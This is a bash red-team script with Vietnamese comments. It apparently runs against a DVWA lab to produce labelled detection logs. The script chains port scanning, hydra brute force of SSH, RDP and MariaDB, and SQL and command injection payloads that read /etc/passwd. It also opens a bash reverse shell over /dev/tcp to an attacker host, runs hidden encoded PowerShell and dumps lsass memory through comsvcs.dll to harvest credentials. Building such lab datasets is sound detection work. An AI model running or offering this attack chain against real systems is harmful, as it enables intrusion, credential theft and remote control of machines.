#!/bin/bash
WEB_IP="192.168.xxx.xxx"
DB_IP="192.168.xxx.xxx"
WIN_IP="192.168.xxx.xxx"
KALI_IP="192.168.xxx.xxx"
COOKIE_JAR="/tmp/dvwa_cookies.txt"

echo "======================================================================"
echo " KHOI CHAY RED TEAM ATTACK -- $(date -Iseconds)"
echo "======================================================================"

echo -e "\n[+] [Phase 1] Quet cong Nmap tren Web Server..."
nmap -p 22,80,443 -sV $WEB_IP

echo -e "\n[+] [Phase 1] Do quet thu muc..."
for path in admin backup config.bak .git phpmyadmin uploads; do
	curl -s -o /dev/null -w "%{http_code} /$path\n" "http://$WEB_IP/$path"
done

echo -e "\n[+] [Phase 2] Bruteforce SSH (that su, dung wordlist)..."
hydra -l nhanvien2 -P /tmp/passlist.txt ssh://$WEB_IP -t 4 -f

echo -e "\n[+] [Phase 2] Bruteforce RDP tren Windows Client..."
hydra -l nhanvien2 -P /tmp/passlist.txt rdp://$WIN_IP -t 4 -f 2>&1 | tee /tmp/rdp_result.log
if grep -qi "not.*support" /tmp/rdp_result.log; then
	echo "    !! Hydra khong ho tro module RDP tren may nay. Can cai: sudo apt install freerdp2-x11"
fi

echo -e "\n[+] [Phase 2] Thu dang nhap trai phep MariaDB..."
hydra -l root -P /tmp/passlist.txt mysql://$DB_IP -t 4 -f

echo -e "\n[+] [Phase 3] Dang nhap DVWA truoc khi tan cong (bat buoc, DVWA can session)..."
rm -f "$COOKIE_JAR"
curl -s -c "$COOKIE_JAR" "http://$WEB_IP/login.php" -o /tmp/dvwa_login_page.html
TOKEN=$(grep -oP "user_token' value='\K[a-f0-9]+" /tmp/dvwa_login_page.html)
curl -s -b "$COOKIE_JAR" -c "$COOKIE_JAR" \
	--data "username=admin&password=password&Login=Login&user_token=$TOKEN" \
	"http://$WEB_IP/login.php" -o /dev/null

echo -e "\n[+] [Phase 3] SQL Injection (dung dung session DVWA)..."
curl -s -b "$COOKIE_JAR" \
  "http://$WEB_IP/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit" -o /dev/null

echo -e "\n[+] [Phase 3] Command Injection (DVWA vulnerabilities/exec, can POST + token rieng)..."
EXEC_PAGE=$(curl -s -b "$COOKIE_JAR" "http://$WEB_IP/vulnerabilities/exec/")
EXEC_TOKEN=$(echo "$EXEC_PAGE" | grep -oP "user_token' value='\K[a-f0-9]+")
curl -s -b "$COOKIE_JAR" \
	--data "ip=127.0.0.1%3Bcat+%2Fetc%2Fpasswd&Submit=Submit&user_token=$EXEC_TOKEN" \
	"http://$WEB_IP/vulnerabilities/exec/" -o /dev/null
echo "    -> Da gui payload SQLi & Command Injection vao dung DVWA."
echo -e "\n[+] [Phase 4] Reverse shell tu Command Injection (can co 'nc -lvnp 4444' chay san tren Kali)..."
REV_PAYLOAD="127.0.0.1%3B+bash+-c+%27bash+-i+%3E%26+%2Fdev%2Ftcp%2F${KALI_IP}%2F4444+0%3E%261%27"
curl -s -b "$COOKIE_JAR" \
	--data "ip=${REV_PAYLOAD}&Submit=Submit&user_token=$EXEC_TOKEN" \
	"http://$WEB_IP/vulnerabilities/exec/" -o /dev/null

echo -e "\n[+] [Phase 5] PowerShell Abuse tren Windows Client (qua SSH)..."
PS_ENCODED=$(echo -n 'Get-Process | Select-Object -First 3 | Out-Null' | iconv -t UTF-16LE | base64 -w 0)
ssh nhanvien2@$WIN_IP "powershell -nop -w hidden -enc $PS_ENCODED"

echo -e "\n[+] [Phase 5] Thu Credential Dumping (dump lsass qua comsvcs.dll)..."
ssh nhanvien2@$WIN_IP 'powershell -Command "$p = Get-Process lsass -ErrorAction SilentlyContinue; if ($p) { rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $p.Id C:\Windows\Temp\lsass_dump.dmp full } else { Write-Output \"lsass khong truy cap duoc (thieu quyen)\" }"' 2>&1 | tee /tmp/dump_result.log
echo "    Luu y: neu tai khoan nhanvien2 KHONG phai admin, lenh nay se bi tu choi quyen."
echo "    Do la ket qua HOP LY: no van tao ra Sysmon Event 10 ghi nhan NO LUC truy cap lsass,"
echo "    du thanh cong hay that bai deu la bang chung cho nhan PowerShellAttack."

echo -e "\n[+] [Phase 5] Malware Execution (EICAR test string - an toan, duoc Defender nhan dien that)..."
ssh nhanvien2@$WIN_IP 'powershell -Command "Set-Content -Path C:\Windows\Temp\eicar_test.txt -Value (\"X5O!P%@AP[4\\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*\")"'
echo "    Da ghi chuoi test EICAR -- day la chuoi kiem thu antivirus CHUAN cua nganh,"
echo "    hoan toan vo hai, nhung Windows Defender se phat hien va canh bao THAT,"
echo "    tao ra dung log Malware Execution ban can (Defender Event 1116/1117)."

echo -e "\n======================================================================"
echo " HOAN THANH DOT TAN CONG -- $(date -Iseconds)"
echo "======================================================================"
